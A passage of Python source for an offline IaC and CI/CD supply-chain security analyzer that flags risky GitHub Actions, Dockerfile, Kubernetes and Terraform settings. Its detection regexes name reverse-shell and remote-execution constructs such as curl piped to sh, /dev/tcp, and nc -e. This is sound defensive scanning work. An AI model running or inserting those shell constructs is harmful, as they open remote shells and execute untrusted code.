"""iac_cicd_supplychain_analyzer.py -- Pure-stdlib IaC & CI/CD Supply-Chain Security Analyzer.

Deterministic, zero-weight static security analyzer for Infrastructure-as-Code and
CI/CD supply-chain artifacts (with optional `trivy config` bridge disabled by default):
  - GitHub Actions workflows (`github_actions`):
      * `cicd.gha.pull_request_target_injection` (`high`, MITRE `T1195.002`)
      * `cicd.gha.unpinned_third_party_action` (`medium`, MITRE `T1195.002`)
      * `cicd.gha.broad_write_all_permissions` (`high`, MITRE `T1098`)
      * `cicd.gha.remote_script_pipe_exec` (`high`, MITRE `T1059`)
  - Dockerfiles & Kubernetes manifests (`dockerfile`, `kubernetes`):
      * `iac.container.privileged_or_host_escape` (`high`, MITRE `T1611`)
      * `iac.container.root_user_or_latest_tag` (`medium`, MITRE `T1610`)
      * `iac.container.remote_script_pipe_exec` (`high`, MITRE `T1059`)
  - Terraform HCL/JSON (`terraform`):
      * `iac.tf.public_wildcard_ingress_or_iam` (`high`, MITRE `T1098`)
      * `iac.tf.unencrypted_storage_or_public_acl` (`medium`, MITRE `T1530`)

Zero hand-tuned weights, zero hardcoded TOOL_P90 floats, basename-only evidence (0 PII),
strictly offline by default (`use_trivy=False`, zero network I/O in `--self-check`).

Standalone CLI:
    python iac_cicd_supplychain_analyzer.py [<path>] [--use-trivy] [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import json
import os
import re
import shutil
import subprocess
import sys
import time
from collections.abc import Sequence
from pathlib import Path
from typing import Annotated, Any

import setup_tools
import tools_re
from models import FindingsDoc, dicts_to_findings, normalize_finding
from typed_graph import REG, Domain

__all__ = [
    "SCHEMA_VERSION",
    "TOOL_NAME",
    "analyze_iac_artifact",
    "analyze_iac_text",
    "audit_iac_cicd_manifest",
    "classify_iac_artifact",
    "discover_trivy_binary",
    "discover_zizmor_binary",
    "main",
    "parse_zizmor_json",
    "run_zizmor_json",
]

SCHEMA_VERSION = "rewb.iac_cicd_supplychain.v1"
TOOL_NAME = "iac_cicd_supplychain_analyzer"

_MAX_READ_BYTES = 2 * 1024 * 1024

_PIPE_EXEC_RE = re.compile(
    r"(?:\b(?:curl|wget)\b[^\n|]{0,240}\|\s*(?:sudo\s+)?(?:sh|bash|zsh|ash|dash|python3?|pwsh|powershell)\b|"
    r"/dev/tcp/\S+|"
    r"\bmkfifo\s+\S+[^\n]{0,160}\b(?:nc|netcat|ncat)\b|"
    r"/bin/(?:ba)?sh\s+-i\b[^\n]{0,120}\|\s*(?:nc|netcat|ncat)\b|"
    r"\b(?:nc|netcat|ncat)\b[^\n]{0,80}\s-e\s+\S+)",
    re.IGNORECASE,
)
_DOCKER_REMOTE_ADD_RE = re.compile(r"^\s*ADD\s+(?:--\S+\s+)*https?://\S+", re.MULTILINE | re.IGNORECASE)
_GHA_RUN_START_RE = re.compile(r"^([ \t]*)(?:-\s*)?run\s*:(.*)$")
_GHA_SHELL_INJ_EXPR_RE = re.compile(
    r"\$\{\{\s*(?:github\.event\.(?:issue|comment|discussion|pull_request|review|head_commit|commits)\b"
    r"|github\.head_ref\b)"
)


def _has_gha_run_untrusted_expr(text: str) -> bool:
    """Linear O(N) YAML `run:` block scanner (zero ReDoS backtracking on large workflows)."""
    in_run = False
    run_indent = 0
    for line in text.splitlines():
        if in_run:
            stripped = line.lstrip(" \t")
            if not stripped:
                continue
            cur_indent = len(line) - len(stripped)
            if cur_indent > run_indent:
                if _GHA_SHELL_INJ_EXPR_RE.search(stripped):
                    return True
                continue
            in_run = False
        m = _GHA_RUN_START_RE.match(line)
        if m:
            tail = m.group(2).strip()
            if _GHA_SHELL_INJ_EXPR_RE.search(tail):
                return True
            in_run = True
            run_indent = len(m.group(1))
    return False
_GHA_USES_RE = re.compile(r"^\s*-?\s*uses\s*:\s*['\"]?([A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+)@([^\s#'\"]+)", re.MULTILINE)
_SHA40_RE = re.compile(r"^[0-9a-fA-F]{40}$")
_GHA_PRT_RE = re.compile(r"\bpull_request_target\b")
_GHA_UNTRUSTED_CTX_RE = re.compile(
    r"(?:github\.event\.pull_request\.(?:head\.(?:sha|ref|repo)|title|body)|"
    r"github\.head_ref|"
    r"github\.event\.(?:issue|comment|discussion)\.(?:title|body))"
)
_GHA_WRITE_ALL_RE = re.compile(r"^\s*permissions\s*:\s*write-all\b", re.MULTILINE)
_GHA_ID_TOKEN_WRITE_RE = re.compile(r"^\s*id-token\s*:\s*write\b", re.MULTILINE)
_GHA_CONTENTS_WRITE_RE = re.compile(r"^\s*(?:contents|packages|security-events)\s*:\s*write\b", re.MULTILINE)

_DOCKER_FROM_RE = re.compile(r"^\s*FROM\s+(?:--platform=\S+\s+)?(\S+)", re.MULTILINE | re.IGNORECASE)
_DOCKER_USER_RE = re.compile(r"^\s*USER\s+(\S+)", re.MULTILINE | re.IGNORECASE)
_DOCKER_PRIV_RE = re.compile(r"(?:--privileged|/var/run/docker\.sock)", re.IGNORECASE)

_K8S_API_RE = re.compile(r"^\s*apiVersion\s*:\s*\S+", re.MULTILINE)
_K8S_KIND_RE = re.compile(
    r"^\s*kind\s*:\s*(?:Pod|Deployment|DaemonSet|StatefulSet|ReplicaSet|Job|CronJob|"
    r"ClusterRole|ClusterRoleBinding|Role|RoleBinding|Service|Ingress|ConfigMap|Secret)\b",
    re.MULTILINE,
)
_K8S_PRIV_RE = re.compile(
    r"(?:\bprivileged\s*:\s*true\b|\bhostPID\s*:\s*true\b|\bhostNetwork\s*:\s*true\b|"
    r"\bhostIPC\s*:\s*true\b|/var/run/docker\.sock|\bSYS_ADMIN\b|\ballowPrivilegeEscalation\s*:\s*true\b)",
    re.IGNORECASE,
)
_K8S_HOSTPATH_ROOT_RE = re.compile(r"hostPath\s*:[\s\S]{0,120}?path\s*:\s*['\"]?/(?:\s|$|['\"])")
_K8S_ROOT_USER_RE = re.compile(r"\brunAsUser\s*:\s*0\b")
_K8S_LATEST_IMAGE_RE = re.compile(r"^\s*-?\s*image\s*:\s*['\"]?([^\s'\"]+:latest)['\"]?", re.MULTILINE)

_TF_WILDCARD_CIDR_RE = re.compile(r"""(?:0\.0\.0\.0/0|::/0)""")
_TF_INGRESS_BLOCK_RE = re.compile(r"\bingress\s*\{")
_TF_JSON_INGRESS_RE = re.compile(r'"ingress"\s*:\s*([\[{])')
_TF_SG_RULE_RE = re.compile(r'\bresource\s+"aws_security_group_rule"\s+"[^"]*"\s*\{')
_TF_VPC_INGRESS_RULE_RE = re.compile(r'\bresource\s+"aws_vpc_security_group_ingress_rule"\s+"[^"]*"\s*\{')
_TF_AZURE_NSG_RE = re.compile(r'\bresource\s+"azurerm_network_security_rule"\s+"[^"]*"\s*\{')
_TF_GCP_FW_RE = re.compile(r'\bresource\s+"google_compute_firewall"\s+"[^"]*"\s*\{')
_TF_WILDCARD_IAM_ACTION_RE = re.compile(r"""(?:Action|actions)\s*[:=]\s*\[?\s*["']\*["']""")
_TF_WILDCARD_IAM_RES_RE = re.compile(r"""(?:Resource|resources)\s*[:=]\s*\[?\s*["']\*["']""")
_TF_PUBLIC_ACL_RE = re.compile(
    r"""(?:\bacl\s*=\s*["'](?:public-read(?:-write)?|authenticated-read)["']|"""
    r"""\b(?:block_public_acls|ignore_public_acls|block_public_policy|restrict_public_buckets)\s*=\s*false\b|"""
    r"""\b(?:allow_nested_items_to_be_public|allow_blob_public_access)\s*=\s*true\b|"""
    r"""\bcontainer_access_type\s*=\s*["'](?:blob|container)["']|"""
    r"""\b(?:member|members)\s*=\s*\[?\s*["']all(?:Authenticated)?Users["'])""",
    re.IGNORECASE,
)
_TF_UNENCRYPTED_RE = re.compile(
    r"""\b(?:encrypted|storage_encrypted|enable_https_traffic_only|https_traffic_only_enabled|kms_key_id_enabled)\s*=\s*false\b""",
    re.IGNORECASE,
)
_TF_S3_BUCKET_RE = re.compile(r'\bresource\s+"aws_s3_bucket"\s+"([^"]+)"\s*\{')
_TF_S3_SSE_RES_RE = re.compile(r'\bresource\s+"aws_s3_bucket_server_side_encryption_configuration"\s+"[^"]*"\s*\{')
_TF_S3_INLINE_SSE_RE = re.compile(
    r"\b(?:server_side_encryption_configuration\s*\{|encrypted\s*=\s*true\b)",
    re.IGNORECASE,
)
_TF_S3_POLICY_RES_RE = re.compile(r'\bresource\s+"aws_s3_bucket_policy"\s+"[^"]*"\s*\{')
_TF_POLICY_ALLOW_RE = re.compile(r"""["']Effect["']\s*:\s*["']Allow["']""", re.IGNORECASE)
_TF_POLICY_PUB_PRINCIPAL_RE = re.compile(
    r"""["']Principal["']\s*:\s*(?:["']\*["']|\{\s*["']AWS["']\s*:\s*\[?\s*["']\*["'])""",
    re.IGNORECASE,
)
_TF_POLICY_CONDITION_RE = re.compile(r"""["']Condition["']\s*:""", re.IGNORECASE)


def _strip_hash_comments(text: str, *, allow_slash_comments: bool = False) -> str:
    """Strip `#` comments (and optional `//`/`/* */` for HCL) outside quotes while preserving newlines."""
    out: list[str] = []
    i = 0
    n = len(text)
    in_quote: str | None = None
    at_line_start = True

    while i < n:
        ch = text[i]
        nxt = text[i + 1] if i + 1 < n else ""

        if in_quote is not None:
            out.append(ch)
            if ch == "\\" and i + 1 < n:
                out.append(nxt)
                i += 2
                continue
            if ch == in_quote:
                in_quote = None
            elif ch == "\n":
                in_quote = None
                at_line_start = True
            i += 1
            continue

        if allow_slash_comments and ch == "/" and nxt == "*":
            end = text.find("*/", i + 2)
            if end == -1:
                out.append("\n" * text[i:].count("\n"))
                break
            out.append("\n" * text[i : end + 2].count("\n") or " ")
            i = end + 2
            continue

        if (allow_slash_comments and ch == "/" and nxt == "/") or (
            ch == "#" and (at_line_start or text[i - 1] in (" ", "\t"))
        ):
            nl = text.find("\n", i)
            if nl == -1:
                break
            out.append("\n")
            i = nl + 1
            at_line_start = True
            continue

        if ch in ('"', "'"):
            in_quote = ch
            at_line_start = False
            out.append(ch)
            i += 1
            continue

        if ch == "\n":
            at_line_start = True
        elif ch not in (" ", "\t", "\r"):
            at_line_start = False

        out.append(ch)
        i += 1

    return "".join(out)


def _extract_balanced_block(text: str, open_idx: int, open_ch: str = "{", close_ch: str = "}") -> str:
    depth = 0
    in_quote: str | None = None
    n = len(text)
    i = open_idx
    while i < n:
        ch = text[i]
        if in_quote is not None:
            if ch == "\\" and i + 1 < n:
                i += 2
                continue
            if ch == in_quote:
                in_quote = None
            i += 1
            continue
        if ch in ('"', "'"):
            in_quote = ch
        elif ch == open_ch:
            depth += 1
        elif ch == close_ch:
            depth -= 1
            if depth == 0:
                return text[open_idx : i + 1]
        i += 1
    return text[open_idx:]


def _has_tf_public_ingress(text: str) -> bool:
    """Detect wildcard 0.0.0.0/0 or ::/0 strictly inside ingress rules (never egress)."""
    for m in _TF_INGRESS_BLOCK_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_JSON_INGRESS_RE.finditer(text):
        och = m.group(1)
        cch = "]" if och == "[" else "}"
        blk = _extract_balanced_block(text, m.end() - 1, och, cch)
        if _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_SG_RULE_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if re.search(r'\btype\s*=\s*"ingress"', blk, re.IGNORECASE) and _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_VPC_INGRESS_RULE_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_AZURE_NSG_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        is_in = re.search(r'\bdirection\s*=\s*"inbound"', blk, re.IGNORECASE) is not None
        is_allow = re.search(r'\baccess\s*=\s*"allow"', blk, re.IGNORECASE) is not None
        if is_in and is_allow and (
            _TF_WILDCARD_CIDR_RE.search(blk)
            or re.search(r'\bsource_address_prefix\s*=\s*"\*"', blk, re.IGNORECASE) is not None
        ):
            return True
    for m in _TF_GCP_FW_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        is_egress = re.search(r'\bdirection\s*=\s*"egress"', blk, re.IGNORECASE) is not None
        if not is_egress and _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    return False


def _find_tf_unencrypted_s3_buckets(text: str) -> list[str]:
    """Return `aws_s3_bucket` resource names lacking inline or companion SSE encryption."""
    sse_blocks = [
        _extract_balanced_block(text, m.end() - 1)
        for m in _TF_S3_SSE_RES_RE.finditer(text)
    ]
    unencrypted: list[str] = []
    for m in _TF_S3_BUCKET_RE.finditer(text):
        name = m.group(1)
        blk = _extract_balanced_block(text, m.end() - 1)
        if _TF_S3_INLINE_SSE_RE.search(blk):
            continue
        ref_pat = re.compile(rf"\baws_s3_bucket\.{re.escape(name)}\b")
        if any(ref_pat.search(sse_blk) for sse_blk in sse_blocks):
            continue
        unencrypted.append(name)
    return unencrypted


def _has_tf_public_s3_policy(text: str) -> bool:
    """Detect `aws_s3_bucket_policy` allowing wildcard Principal '*' without Condition."""
    for m in _TF_S3_POLICY_RES_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if (
            _TF_POLICY_ALLOW_RE.search(blk)
            and _TF_POLICY_PUB_PRINCIPAL_RE.search(blk)
            and not _TF_POLICY_CONDITION_RE.search(blk)
        ):
            return True
    return False


def _safe_basename(path_or_name: str | Path) -> str:
    raw = str(path_or_name or "artifact")
    base = Path(raw.replace("\\", "/")).name
    return base or "artifact"


def discover_trivy_binary() -> str | None:
    """Locate optional `trivy` binary via env var, user local bin dir, or PATH."""
    env_override = os.environ.get("REWB_TRIVY_BIN", "").strip()
    if env_override and Path(env_override).is_file():
        return str(Path(env_override))
    local_app = os.environ.get("LOCALAPPDATA", "").strip()
    if local_app:
        for fname in ("trivy.exe", "trivy"):
            cand = Path(local_app) / "tool-graph" / "bin" / fname
            if cand.is_file():
                return str(cand)
    return shutil.which("trivy")


def discover_zizmor_binary() -> str | None:
    """Locate optional `zizmor` binary via `REWB_ZIZMOR_BIN` or `setup_tools.find_installed_binary`."""
    env_override = os.environ.get("REWB_ZIZMOR_BIN", "").strip()
    if env_override and Path(env_override).is_file():
        return str(Path(env_override))
    return setup_tools.find_installed_binary("zizmor")


def classify_iac_artifact(path: str | Path, *, content: str | None = None) -> str:
    """Classify an artifact path/content into an IaC/CI-CD family or `'not_iac'`."""
    raw_str = str(path or "").replace("\\", "/")
    p = Path(raw_str)
    name_low = p.name.lower()
    suffix_low = p.suffix.lower()

    if name_low == "dockerfile" or name_low.startswith("dockerfile.") or name_low.endswith(".dockerfile"):
        return "dockerfile"
    if suffix_low == ".tf" or name_low.endswith(".tf.json"):
        return "terraform"

    if suffix_low in (".yml", ".yaml"):
        if ".github/workflows/" in raw_str.lower():
            return "github_actions"
        text = content
        if text is None and Path(path).is_file():
            try:
                text = Path(path).read_bytes()[:65536].decode("utf-8", errors="ignore")
            except OSError:
                text = ""
        if text:
            if _K8S_API_RE.search(text) and _K8S_KIND_RE.search(text):
                return "kubernetes"
            if (
                re.search(r"^\s*['\"]?on['\"]?\s*:", text, re.MULTILINE)
                and re.search(r"^\s*jobs\s*:", text, re.MULTILINE)
                and "runs-on:" in text
            ):
                return "github_actions"
    return "not_iac"


def _decide(findings: Sequence[dict[str, Any]]) -> str:
    verdict_findings = [f for f in findings if f.get("authority") != "enrichment"]
    highs = sum(1 for f in verdict_findings if f.get("severity") == "high")
    meds = sum(1 for f in verdict_findings if f.get("severity") == "medium")
    if highs >= 1:
        return "block"
    if meds >= 1:
        return "warn"
    return "allow"


def _analyze_gha(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    has_prt_ctx = bool(_GHA_PRT_RE.search(text) and _GHA_UNTRUSTED_CTX_RE.search(text))
    has_run_expr_inj = _has_gha_run_untrusted_expr(text)
    if has_prt_ctx or has_run_expr_inj:
        findings.append({
            "rule": "cicd.gha.pull_request_target_injection",
            "severity": "high",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Workflow interpolates untrusted GitHub event context into pull_request_target or shell run block.",
            "evidence": {
                "trigger": "pull_request_target" if has_prt_ctx else "run_shell_expression_injection",
            },
        })

    unpinned: list[str] = []
    for match in _GHA_USES_RE.finditer(text):
        action_name, ref = match.group(1), match.group(2)
        if not _SHA40_RE.match(ref):
            unpinned.append(f"{action_name}@{ref}")
            if len(unpinned) >= 8:
                break
    if unpinned:
        findings.append({
            "rule": "cicd.gha.unpinned_third_party_action",
            "severity": "medium",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Workflow references {len(unpinned)} unpinned third-party action(s) without 40-char commit SHA.",
            "evidence": {"unpinned_actions": unpinned},
        })

    if _GHA_WRITE_ALL_RE.search(text) or (
        _GHA_ID_TOKEN_WRITE_RE.search(text) and _GHA_CONTENTS_WRITE_RE.search(text)
    ):
        findings.append({
            "rule": "cicd.gha.broad_write_all_permissions",
            "severity": "high",
            "mitre": ["T1098"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Workflow grants broad write-all or elevated id-token+contents write permissions.",
            "evidence": {"write_all": bool(_GHA_WRITE_ALL_RE.search(text))},
        })

    if _PIPE_EXEC_RE.search(text):
        findings.append({
            "rule": "cicd.gha.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Workflow pipes remote curl/wget script directly into a shell or interpreter.",
            "evidence": {"pattern": "remote_pipe_exec"},
        })
    return findings


def _analyze_dockerfile(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if _DOCKER_PRIV_RE.search(text):
        findings.append({
            "rule": "iac.container.privileged_or_host_escape",
            "severity": "high",
            "mitre": ["T1611"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Dockerfile references privileged execution or host Docker socket.",
            "evidence": {"kind": "dockerfile"},
        })

    from_matches = list(_DOCKER_FROM_RE.finditer(text))
    from_images = [m.group(1) for m in from_matches]
    final_stage = text[from_matches[-1].end() :] if from_matches else ""
    users = [m.group(1).strip().lower() for m in _DOCKER_USER_RE.finditer(final_stage)]
    has_latest = any(
        img.lower().endswith(":latest") or (":" not in img and "@sha256:" not in img.lower() and img.lower() != "scratch")
        for img in from_images
    )
    runs_as_root = bool(from_images) and (not users or users[-1] in ("root", "0", "0:0"))
    if has_latest or runs_as_root:
        findings.append({
            "rule": "iac.container.root_user_or_latest_tag",
            "severity": "medium",
            "mitre": ["T1610"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Dockerfile uses floating/latest base image tag or runs final stage as root.",
            "evidence": {"has_latest_or_unpinned_tag": has_latest, "runs_as_root": runs_as_root},
        })

    if _PIPE_EXEC_RE.search(text) or _DOCKER_REMOTE_ADD_RE.search(text):
        findings.append({
            "rule": "iac.container.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Dockerfile fetches unverified remote HTTP ADD payload or pipes curl/wget into a shell.",
            "evidence": {"kind": "dockerfile"},
        })
    return findings


def _analyze_kubernetes(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if _K8S_PRIV_RE.search(text) or _K8S_HOSTPATH_ROOT_RE.search(text):
        findings.append({
            "rule": "iac.container.privileged_or_host_escape",
            "severity": "high",
            "mitre": ["T1611"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Kubernetes manifest enables privileged container, host namespace sharing, or host root mount.",
            "evidence": {"kind": "kubernetes"},
        })

    has_root = bool(_K8S_ROOT_USER_RE.search(text))
    latest_imgs = [m.group(1) for m in _K8S_LATEST_IMAGE_RE.finditer(text)][:4]
    if has_root or latest_imgs:
        findings.append({
            "rule": "iac.container.root_user_or_latest_tag",
            "severity": "medium",
            "mitre": ["T1610"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Kubernetes manifest specifies runAsUser: 0 or floating ':latest' container image.",
            "evidence": {"run_as_root": has_root, "latest_images": latest_imgs},
        })

    if _PIPE_EXEC_RE.search(text):
        findings.append({
            "rule": "iac.container.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Kubernetes manifest pipes remote curl/wget payload directly into a shell.",
            "evidence": {"kind": "kubernetes"},
        })
    return findings


def _analyze_terraform(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    public_ingress = _has_tf_public_ingress(text)
    wildcard_iam = bool(_TF_WILDCARD_IAM_ACTION_RE.search(text) and _TF_WILDCARD_IAM_RES_RE.search(text))
    if public_ingress or wildcard_iam:
        findings.append({
            "rule": "iac.tf.public_wildcard_ingress_or_iam",
            "severity": "high",
            "mitre": ["T1098"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Terraform defines 0.0.0.0/0 public ingress or wildcard IAM Action/Resource '*'.",
            "evidence": {"public_ingress": public_ingress, "wildcard_iam": wildcard_iam},
        })

    public_acl = bool(_TF_PUBLIC_ACL_RE.search(text)) or _has_tf_public_s3_policy(text)
    unencrypted_buckets = _find_tf_unencrypted_s3_buckets(text)
    unencrypted = bool(_TF_UNENCRYPTED_RE.search(text)) or bool(unencrypted_buckets)
    if public_acl or unencrypted:
        evidence: dict[str, Any] = {
            "public_acl": public_acl,
            "unencrypted_storage": unencrypted,
        }
        if unencrypted_buckets:
            evidence["unencrypted_s3_buckets"] = unencrypted_buckets[:8]
        findings.append({
            "rule": "iac.tf.unencrypted_storage_or_public_acl",
            "severity": "medium",
            "mitre": ["T1530"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Terraform configures public storage ACL/policy or omits storage/transport encryption.",
            "evidence": evidence,
        })
    return findings


def analyze_iac_text(text: str, *, kind: str, artifact_name: str = "artifact") -> dict[str, Any]:
    """Run deterministic zero-weight IaC/CI-CD analysis on in-memory text."""
    started = time.perf_counter()
    safe_name = _safe_basename(artifact_name)
    if kind == "github_actions":
        findings = _analyze_gha(_strip_hash_comments(text), safe_name)
    elif kind == "dockerfile":
        findings = _analyze_dockerfile(_strip_hash_comments(text), safe_name)
    elif kind == "kubernetes":
        findings = _analyze_kubernetes(_strip_hash_comments(text), safe_name)
    elif kind == "terraform":
        findings = _analyze_terraform(_strip_hash_comments(text, allow_slash_comments=True), safe_name)
    else:
        findings = []

    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "tool": TOOL_NAME,
        "artifact": safe_name,
        "iac_kind": kind,
        "findings": findings,
        "decision": _decide(findings),
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


_EXT_SEV_MAP: dict[str, str] = {
    "CRITICAL": "high",
    "HIGH": "high",
    "MEDIUM": "medium",
    "MODERATE": "medium",
    "LOW": "low",
    "INFO": "info",
    "INFORMATIONAL": "info",
    "UNKNOWN": "info",
}


def parse_zizmor_json(
    raw_json: str | list[Any] | dict[str, Any],
    *,
    artifact_name: str = "artifact",
) -> list[dict[str, Any]]:
    """Pure parser for `zizmor --format json` output -> canonical `authority='enrichment'` findings."""
    parsed: Any = raw_json
    if isinstance(raw_json, str):
        s = raw_json.strip()
        if not s:
            return []
        try:
            parsed = json.loads(s)
        except json.JSONDecodeError:
            return []
    if isinstance(parsed, dict):
        items = parsed.get("findings") or parsed.get("results") or []
    elif isinstance(parsed, list):
        items = parsed
    else:
        return []

    safe_name = _safe_basename(artifact_name)
    out: list[dict[str, Any]] = []
    for entry in items:
        if not isinstance(entry, dict):
            continue
        ident = str(entry.get("ident") or entry.get("id") or "audit").strip()
        slug = re.sub(r"[^a-zA-Z0-9_.-]+", "_", ident).strip("_").lower() or "audit"
        det = entry.get("determinations") if isinstance(entry.get("determinations"), dict) else {}
        raw_sev = str(det.get("severity") or entry.get("severity") or "MEDIUM").upper()
        severity = _EXT_SEV_MAP.get(raw_sev, "medium")
        desc = str(entry.get("desc") or entry.get("message") or f"Zizmor audit hit: {ident}").strip()
        confidence = str(det.get("confidence") or "").strip()
        raw_item = {
            "rule": f"cicd.zizmor.{slug}",
            "severity": severity,
            "authority": "enrichment",
            "tool": "zizmor",
            "artifact": safe_name,
            "message": desc[:240],
            "evidence": {
                "ident": ident,
                "confidence": confidence,
                "artifact": safe_name,
            },
        }
        out.append(normalize_finding(raw_item, "zizmor", strict_internal=False).model_dump())
    return out


def run_zizmor_json(
    path: str | Path,
    *,
    use_zizmor: bool = False,
    timeout_s: float = 15.0,
) -> dict[str, Any]:
    """Run optional offline `zizmor --format json --offline <file>` on a GitHub Actions workflow."""
    bin_path = discover_zizmor_binary()
    if not use_zizmor:
        return {
            "status": "skipped_disabled",
            "available": bin_path is not None,
            "authority": "enrichment",
            "finding_count": 0,
            "findings": [],
        }
    if not bin_path:
        return {
            "status": "skipped_missing_binary",
            "available": False,
            "authority": "enrichment",
            "finding_count": 0,
            "findings": [],
        }
    p = Path(path)
    started = time.perf_counter()
    try:
        proc = subprocess.run(
            [bin_path, "--format", "json", "--offline", str(p)],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=max(1.0, float(timeout_s)),
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return {
            "status": f"error:{type(exc).__name__}",
            "available": True,
            "authority": "enrichment",
            "finding_count": 0,
            "findings": [],
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }

    findings = parse_zizmor_json(proc.stdout or "", artifact_name=_safe_basename(p))
    stdout_ok = (proc.stdout or "").lstrip().startswith(("[", "{"))
    return {
        "status": "ok" if (proc.returncode == 0 or stdout_ok) else f"rc:{proc.returncode}",
        "available": True,
        "authority": "enrichment",
        "finding_count": len(findings),
        "findings": findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _run_trivy_config(
    path: Path,
    *,
    use_trivy: bool | None,
    timeout_s: float,
    iac_kind: str = "",
) -> dict[str, Any]:
    bin_path = discover_trivy_binary()
    if use_trivy is False:
        return {
            "status": "skipped_disabled",
            "available": bin_path is not None,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
        }
    if use_trivy is None and iac_kind == "not_iac":
        return {
            "status": "skipped_not_iac",
            "available": bin_path is not None,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
        }
    if not bin_path:
        return {
            "status": "skipped_missing_binary",
            "available": False,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
        }
    started = time.perf_counter()
    try:
        proc = subprocess.run(
            [bin_path, "config", "--format", "json", "--quiet", str(path)],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=max(1.0, float(timeout_s)),
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return {
            "status": f"error:{type(exc).__name__}",
            "available": True,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }
    safe_name = _safe_basename(path)
    trivy_findings: list[dict[str, Any]] = []
    if proc.stdout.strip().startswith("{"):
        try:
            obj = json.loads(proc.stdout)
            for res in obj.get("Results") or []:
                if not isinstance(res, dict):
                    continue
                for mis in res.get("Misconfigurations") or []:
                    if not isinstance(mis, dict):
                        continue
                    avd_id = str(mis.get("AVDID") or mis.get("ID") or "misconfig").strip()
                    slug = re.sub(r"[^a-zA-Z0-9_.-]+", "_", avd_id).strip("_").lower() or "misconfig"
                    sev = _EXT_SEV_MAP.get(str(mis.get("Severity") or "MEDIUM").upper(), "medium")
                    title = str(mis.get("Title") or mis.get("Message") or avd_id).strip()
                    trivy_findings.append(
                        normalize_finding(
                            {
                                "rule": f"iac.trivy.{slug}",
                                "severity": sev,
                                "authority": "enrichment",
                                "tool": "trivy_config",
                                "artifact": safe_name,
                                "message": title[:240],
                                "evidence": {"id": avd_id, "artifact": safe_name},
                            },
                            "trivy_config",
                            strict_internal=False,
                        ).model_dump()
                    )
        except json.JSONDecodeError:
            pass
    return {
        "status": "ok" if proc.returncode == 0 else f"rc:{proc.returncode}",
        "available": True,
        "authority": "enrichment",
        "misconfigs": len(trivy_findings),
        "findings": trivy_findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def analyze_iac_artifact(
    path: str | Path,
    *,
    use_trivy: bool | None = None,
    use_zizmor: bool = False,
    timeout_s: float = 15.0,
) -> dict[str, Any]:
    """Classify and analyze an IaC or CI/CD file on disk.

    When `use_trivy is None`, auto-enables `trivy config` with `authority="enrichment"`
    if `trivy` is installed and the artifact is classified as IaC. Explicit `use_trivy=False`
    always disables `trivy`.
    """
    started = time.perf_counter()
    p = Path(path)
    safe_name = _safe_basename(p)
    if not p.is_file():
        return {
            "schema": SCHEMA_VERSION,
            "schema_version": SCHEMA_VERSION,
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "iac_kind": "not_iac",
            "findings": [],
            "enrichment_findings": [],
            "decision": "inconclusive",
            "trivy_probe": _run_trivy_config(p, use_trivy=False, timeout_s=timeout_s, iac_kind="not_iac"),
            "zizmor_probe": run_zizmor_json(p, use_zizmor=False, timeout_s=timeout_s),
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }

    text = p.read_bytes()[:_MAX_READ_BYTES].decode("utf-8", errors="ignore")
    kind = classify_iac_artifact(p, content=text)
    report = analyze_iac_text(text, kind=kind, artifact_name=safe_name)
    trivy_probe = _run_trivy_config(p, use_trivy=use_trivy, timeout_s=timeout_s, iac_kind=kind)
    zizmor_probe = run_zizmor_json(
        p,
